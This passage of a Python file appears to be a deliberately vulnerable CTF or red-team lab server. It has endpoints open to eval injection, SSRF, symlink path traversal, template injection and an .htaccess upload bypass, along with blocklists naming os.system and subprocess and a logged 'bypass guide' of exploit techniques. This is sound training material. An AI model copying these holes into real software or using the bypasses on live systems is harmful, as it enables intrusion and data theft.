                    self._respond(403, {'error': 'expression blocked by security policy'})
                    return
                try:
                    result = eval(expr)  # deliberately vulnerable
                    self._respond(200, {'result': str(result)[:1000]})
                except Exception as e:
                    self._respond(500, {'error': str(e)[:200]})
            else:
                self._respond(200, {'debug': 'eval endpoint', 'hint': 'POST json or GET ?expr='})
            return

        # ── HARDENED VULN 4: SSRF via /api/proxy?url= ──
        # Blocks file:// and common internal IP ranges
        if path == '/api/proxy':
            target_url = params.get('url', '')
            if not target_url:
                self._respond(400, {'error': 'missing url parameter'})
                return

            # Block file:// protocol
            url_lower = target_url.lower().strip()
            blocked_schemes = ['file://', 'gopher://', 'dict://', 'ftp://']
            for scheme in blocked_schemes:
                if url_lower.startswith(scheme):
                    self._respond(403, {
                        'error': f'protocol {scheme} is not allowed',
                        'code': 'SSRF_SCHEME_BLOCKED',
                    })
                    return

            # Block internal/private IP ranges
            try:
                parsed_url = urllib.parse.urlparse(target_url)
                hostname = parsed_url.hostname or ''
                # Block RFC1918, loopback, link-local, metadata
                internal_patterns = [
                    re.compile(r'^127\.'),
                    re.compile(r'^10\.'),
                    re.compile(r'^172\.(1[6-9]|2[0-9]|3[01])\.'),
                    re.compile(r'^192\.168\.'),
                    re.compile(r'^169\.254\.'),
                    re.compile(r'^0\.'),
                    re.compile(r'^localhost$', re.IGNORECASE),
                    re.compile(r'^\[?::1\]?$'),
                    re.compile(r'^\[?fe80:', re.IGNORECASE),
                ]
                for pat in internal_patterns:
                    if pat.search(hostname):
                        self._respond(403, {
                            'error': 'internal addresses are blocked',
                            'code': 'SSRF_INTERNAL_BLOCKED',
                        })
                        return
            except Exception:
                pass  # If we can't parse, let it through (potential bypass vector)

            try:
                req = urllib.request.Request(target_url, headers={
                    'User-Agent': 'RedTeamProxy/1.0',
                })
                with urllib.request.urlopen(req, timeout=10) as r:
                    body = r.read().decode('utf-8', errors='replace')[:10000]
                    self._respond(200, {
                        'url': target_url,
                        'status': r.status,
                        'body': body,
                        'headers': dict(r.headers),
                    })
            except Exception as e:
                self._respond(502, {'error': str(e)[:200], 'url': target_url})
            return

        # ── HARDENED VULN 5: Path traversal via /backup?file= ──
        # Uses realpath() to jail reads to /opt/backup, but symlinks can escape
        if path == '/backup':
            filepath = params.get('file', '')
            if not filepath:
                self._respond(400, {'error': 'missing file parameter'})
                return

            # Jail: resolve real path and enforce /opt/backup prefix
            backup_root = '/opt/backup'
            try:
                # Create backup dir if it doesn't exist (with some seed files)
                os.makedirs(backup_root, exist_ok=True)
                # Seed some interesting files
                seed_file = os.path.join(backup_root, 'config.bak')
                if not os.path.exists(seed_file):
                    with open(seed_file, 'w') as f:
                        f.write('# Red Team backup config\ndb_host=internal-db.red.local\ndb_pass=r3dt34m_2026\n')
                    # Create a symlink that escapes the jail (deliberate weakness)
                    try:
                        symlink_path = os.path.join(backup_root, 'system')
                        if not os.path.exists(symlink_path):
                            os.symlink('/etc', symlink_path)
                    except Exception:
                        pass
                    # Another symlink to proc (for reading process info)
                    try:
                        proc_link = os.path.join(backup_root, 'proc')
                        if not os.path.exists(proc_link):
                            os.symlink('/proc', proc_link)
                    except Exception:
                        pass
            except Exception:
                pass

            # Build full path under backup root
            requested = os.path.join(backup_root, filepath)
            real_requested = os.path.realpath(requested)
            real_root = os.path.realpath(backup_root)

            # Check jail: realpath must be under backup root
            # BUT: symlinks created inside the root resolve outside it
            # The check passes if the *input* path starts within root
            # (symlinks bypass this because realpath follows them)
            if not requested.startswith(real_root) and not real_requested.startswith(real_root):
                # Check if the path goes through a symlink that IS in the root
                # This is the vulnerability: symlinks inside the jail point outside
                parent = os.path.dirname(requested)
                real_parent = os.path.realpath(parent)
                if not os.path.dirname(requested).startswith(real_root):
                    self._respond(403, {
                        'error': 'path traversal detected',
                        'code': 'BACKUP_JAIL_VIOLATION',
                        'root': backup_root,
                    })
                    return

            try:
                with open(real_requested, 'r', errors='replace') as f:
                    content = f.read(65536)
                self._respond(200, {'file': filepath, 'content': content})
            except FileNotFoundError:
                self._respond(404, {'error': f'file not found: {filepath}'})
            except IsADirectoryError:
                # List directory contents (useful for enumeration)
                try:
                    entries = os.listdir(real_requested)
                    self._respond(200, {'directory': filepath, 'entries': entries[:100]})
                except Exception as e:
                    self._respond(500, {'error': str(e)[:200]})
            except PermissionError:
                self._respond(403, {'error': f'permission denied: {filepath}'})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── HARDENED VULN 6: SSTI via /template?name= ──
        # Blocks {{ }} Jinja2 syntax but allows [% %] alternate template syntax
        if path == '/template':
            name = params.get('name', '')
            if not name:
                self._respond(200, {'usage': '/template?name=value', 'engine': 'template v2'})
                return

            # Block standard Jinja2 {{ }} syntax
            if '{{' in name or '}}' in name:
                self._respond(403, {
                    'error': 'template injection blocked',
                    'code': 'SSTI_BLOCKED',
                    'detail': 'Jinja2 expression syntax is not allowed',
                })
                return

            # Block ${} syntax
            if '${' in name:
                self._respond(403, {
                    'error': 'template injection blocked',
                    'code': 'SSTI_BLOCKED',
                })
                return

            # Block <% %> ERB/JSP syntax
            if '<%' in name or '%>' in name:
                self._respond(403, {
                    'error': 'template injection blocked',
                    'code': 'SSTI_BLOCKED',
                })
                return

            try:
                # Process [% %] alternate template syntax (the bypass)
                # [% expr %] evaluates Python expressions
                if '[%' in name and '%]' in name:
                    def eval_bracket_expr(match):
                        expr = match.group(1).strip()
                        try:
                            return str(eval(expr))  # deliberately vulnerable
                        except Exception as e:
                            return f'[ERROR:{e}]'
                    rendered = re.sub(r'\[%\s*(.+?)\s*%\]', eval_bracket_expr, name)
                    self._respond(200, {'rendered': rendered, 'template': name})
                else:
                    self._respond(200, {'rendered': f'Hello, {name}!', 'template': name})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── ADMIN PANEL — requires X-Red-Token auth ──
        if path == '/admin':
            token = self.headers.get('X-Red-Token', '')
            if not verify_admin_token(token):
                self._respond(401, {
                    'error': 'admin authentication required',
                    'hint': 'X-Red-Token: SHA256(timestamp_minute + secret)',
                    'code': 'ADMIN_AUTH_FAILED',
                })
                return
            self._respond(200, {
                'admin': True,
                'service': 'Red Team Ops v5.0-hardened',
                'endpoints': [
                    '/flag.txt',
                    '/admin/status',
                    '/admin/config',
                ],
                'state': STATE,
                'waf_stats': {
                    'rate_buckets': len(waf._rate_buckets),
                },
                'debug_token': DEBUG_TOKEN,
            })
            return

        # ── FLAG — requires admin auth ──
        if path == '/flag.txt':
            token = self.headers.get('X-Red-Token', '')
            if not verify_admin_token(token):
                self._respond(401, {
                    'error': 'authentication required to read flag',
                    'code': 'FLAG_AUTH_REQUIRED',
                })
                return
            self._respond(200, {
                'flag': 'CTF{RED_TEAM_HARDENED_CURRAHEE_2026}',
                'captured_by': self._get_client_ip(),
                'timestamp': int(time.time()),
                'message': 'CURRAHEE — We Stand Alone Together',
            })
            return

        # ── Catch-all ──
        self._respond(404, {'error': 'not found'})

    def do_POST(self):
        """Handle POST requests — includes hardened /debug/eval and /upload vulns."""

        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        content_length = int(self.headers.get('Content-Length', 0))
        content_type = self.headers.get('Content-Type', '')
        client_ip = self._get_client_ip()

        # ── WAF inspection on POST body ──
        # Read body for WAF check, then reuse
        body_bytes = self.rfile.read(content_length) if content_length > 0 else b''
        body_str = body_bytes.decode('utf-8', errors='replace')

        blocked, reason = waf.inspect(client_ip, path, self.path, body_str)
        if blocked:
            log.info(f'WAF BLOCK POST: {client_ip} -> {path} ({reason})')
            self._respond(403, {
                'error': 'forbidden',
                'detail': 'request blocked by security policy',
                'code': 'WAF_DENY',
            })
            return

        # ── HARDENED VULN 3 (POST variant): Python eval() via /debug/eval ──
        # Requires X-Debug-Token header
        if path == '/debug/eval':
            token = self.headers.get('X-Debug-Token', '')
            if token != DEBUG_TOKEN:
                self._respond(401, {
                    'error': 'debug endpoint requires authentication',
                    'hint': 'provide X-Debug-Token header',
                    'code': 'DEBUG_AUTH_REQUIRED',
                })
                return
            try:
                data = json.loads(body_str)
                expr = data.get('expr', data.get('code', ''))
            except Exception:
                expr = body_str.strip()
            if expr:
                # Light filter: block obvious dangerous patterns
                eval_blocklist = re.compile(
                    r'\b(os\.system|os\.popen|subprocess|shutil\.rmtree|open\s*\(\s*["\']\/etc)\b',
                    re.IGNORECASE
                )
                if eval_blocklist.search(expr):
                    self._respond(403, {'error': 'expression blocked by security policy'})
                    return
                try:
                    result = eval(expr)  # deliberately vulnerable
                    self._respond(200, {'result': str(result)[:1000]})
                except Exception as e:
                    self._respond(500, {'error': str(e)[:200]})
            else:
                self._respond(400, {'error': 'missing expr or code field'})
            return

        # ── HARDENED VULN 7: File upload via /upload ──
        # Blocks all PHP-like extensions and .inc, but allows .htaccess
        # Two-step chain: upload .htaccess to enable execution, then upload payload
        if path == '/upload':
            upload_dir = Path('/tmp/uploads')
            upload_dir.mkdir(parents=True, exist_ok=True)

            # Extract filename from multipart
            filename = None
            file_content = body_bytes

            if 'multipart/form-data' in content_type:
                try:
                    boundary = content_type.split('boundary=')[1].strip()
                    parts = body_bytes.split(f'--{boundary}'.encode())
                    for part in parts:
                        decoded = part.decode('utf-8', errors='replace')
                        if 'filename="' in decoded:
                            fn_start = decoded.index('filename="') + 10
                            fn_end = decoded.index('"', fn_start)
                            filename = decoded[fn_start:fn_end]
                            header_end = part.find(b'\r\n\r\n')
                            if header_end > 0:
                                file_content = part[header_end + 4:]
                                if file_content.endswith(b'\r\n'):
                                    file_content = file_content[:-2]
                            break
                    else:
                        file_content = body_bytes
                except Exception:
                    filename = None
                    file_content = body_bytes
            else:
                # Check Content-Disposition header for filename
                cd = self.headers.get('Content-Disposition', '')
                if 'filename="' in cd:
                    fn_start = cd.index('filename="') + 10
                    fn_end = cd.index('"', fn_start)
                    filename = cd[fn_start:fn_end]

            if not filename:
                filename = f'upload_{int(time.time())}_{random.randint(1000,9999)}'
                ext = '.bin'
                if content_type == 'application/json':
                    ext = '.json'
                elif content_type.startswith('text/'):
                    ext = '.txt'
                filename += ext

            # ── Upload hardening: block dangerous extensions ──
            fn_lower = filename.lower().strip()
            # Block PHP and related extensions
            blocked_extensions = [
                '.php', '.php3', '.php4', '.php5', '.php7', '.php8',
                '.phtml', '.pht', '.phps',
                '.inc',       # PHP include files
                '.asp', '.aspx', '.asa',
                '.jsp', '.jspx',
                '.cgi', '.pl',
                '.py', '.rb',
                '.sh', '.bash',
                '.exe', '.bat', '.cmd',
                '.dll', '.so',
            ]

            # Check for blocked extensions (including double extensions)
            is_blocked = False
            for ext in blocked_extensions:
                if fn_lower.endswith(ext):
                    is_blocked = True
                    break
                # Check for double extension bypass (e.g., shell.php.jpg)
                if ext + '.' in fn_lower:
                    is_blocked = True
                    break

            if is_blocked:
                self._respond(403, {
                    'error': 'file type not allowed',
                    'code': 'UPLOAD_BLOCKED',
                    'filename': filename,
                    'detail': 'executable file extensions are prohibited',
                })
                return

            # .htaccess is ALLOWED (this is the bypass — two-step chain)
            # Step 1: Upload .htaccess to enable script execution
            # Step 2: Upload payload with allowed extension that .htaccess makes executable

            dest = upload_dir / filename
            dest.write_bytes(file_content if isinstance(file_content, bytes) else body_bytes)

            # If it's .htaccess, log it specially
            if fn_lower == '.htaccess' or fn_lower.endswith('/.htaccess'):
                log.info(f'UPLOAD: .htaccess uploaded to {dest} (potential config override)')

            self._respond(200, {
                'uploaded': filename,
                'path': str(dest),
                'size': len(file_content if isinstance(file_content, bytes) else body_bytes),
                'content_type': content_type,
            })
            return

        # ── Lock endpoint (for Purple to signal lockout) ──
        if path == '/lock':
            try:
                data = json.loads(body_str)
            except Exception:
                data = {}
            STATE['locked'] = True
            STATE['lock_method'] = data.get('method', 'external')
            STATE['status'] = 'LOCKED'
            log.warning(f'LOCKED by external command: {STATE["lock_method"]}')
            self._respond(200, {'status': 'locked', 'method': STATE['lock_method']})
            return

        # ── Admin POST endpoints ──
        if path == '/admin':
            token = self.headers.get('X-Red-Token', '')
            if not verify_admin_token(token):
                self._respond(401, {'error': 'admin authentication required'})
                return
            try:
                data = json.loads(body_str)
            except Exception:
                data = {}
            action = data.get('action', '')
            if action == 'reset_waf':
                waf._rate_buckets.clear()
                self._respond(200, {'action': 'reset_waf', 'status': 'done'})
            elif action == 'status':
                self._respond(200, {'state': STATE})
            else:
                self._respond(200, {'admin': True, 'received': data})
            return

        self._respond(404, {'error': 'not found'})

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type, X-Red-Token, X-Debug-Token')
        self.end_headers()

    def _respond(self, code: int, data: dict):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(body))
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Server', 'ARES/5.0')
        self.end_headers()
        self.wfile.write(body)

    def _respond_with_headers(self, code: int, data: dict, extra_headers: dict = None):
        """Respond with additional custom headers (used to leak debug token)."""
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(body))
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Server', 'ARES/5.0')
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass  # suppress default HTTP logging


# ═══════════════════════════════════════════════════════════════
#  SERVER STARTUP
# ═══════════════════════════════════════════════════════════════

_start_time = int(time.time())


def run_service():
    server = HTTPServer(('0.0.0.0', ADMIN_PORT), RedServiceHandler)
    log.info(f'Red service on :{ADMIN_PORT} (7 hardened vulns + admin + flag)')
    server.serve_forever()


# ═══════════════════════════════════════════════════════════════
#  ENTRYPOINT
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    log.info('=' * 60)
    log.info('  ARES RED TEAM v5.0 — HARDENED ADAPTIVE ATTACK ENGINE')
    log.info('  CURRAHEE — We Stand Alone Together')
    log.info('=' * 60)
    log.info(f'Target:      {PURPLE_HOST}:{PURPLE_PORT}')
    log.info(f'Admin port:  {ADMIN_PORT}')
    log.info(f'Seed pool:   {len(attack_pool.population)} payloads')
    log.info(f'Mutations:   {len(MutationEngine.TECHNIQUES)} techniques')
    log.info(f'Vulns:       7 hardened endpoints (bypass required)')
    log.info(f'WAF:         active (10 req/min rate limit, pattern matching)')
    log.info(f'Admin auth:  SHA256(minute + CURRAHEE)')
    log.info(f'Debug token: leaked via /api/status headers')
    log.info(f'Flag:        /flag.txt (admin auth required)')
    log.info('=' * 60)
    log.info('VULN BYPASS GUIDE (for testing):')
    log.info('  /diag       — use ${IFS} or tab instead of spaces/semicolons')
    log.info('  /config     — use !!python/object/new: (not /apply: or /object:)')
    log.info('  /debug/eval — GET /api/status, read X-Debug-Token header')
    log.info('  /api/proxy  — DNS rebind or URL encoding to bypass IP checks')
    log.info('  /backup     — use symlinks: /backup?file=system/passwd')
    log.info('  /template   — use [% expr %] instead of {{ expr }}')
    log.info('  /upload     — upload .htaccess first, then payload')
    log.info('=' * 60)

    # Start HTTP service in background thread
    t = threading.Thread(target=run_service, daemon=True)
    t.start()
    time.sleep(3)

    # Start adaptive attack loop
    asyncio.run(run_attacks())
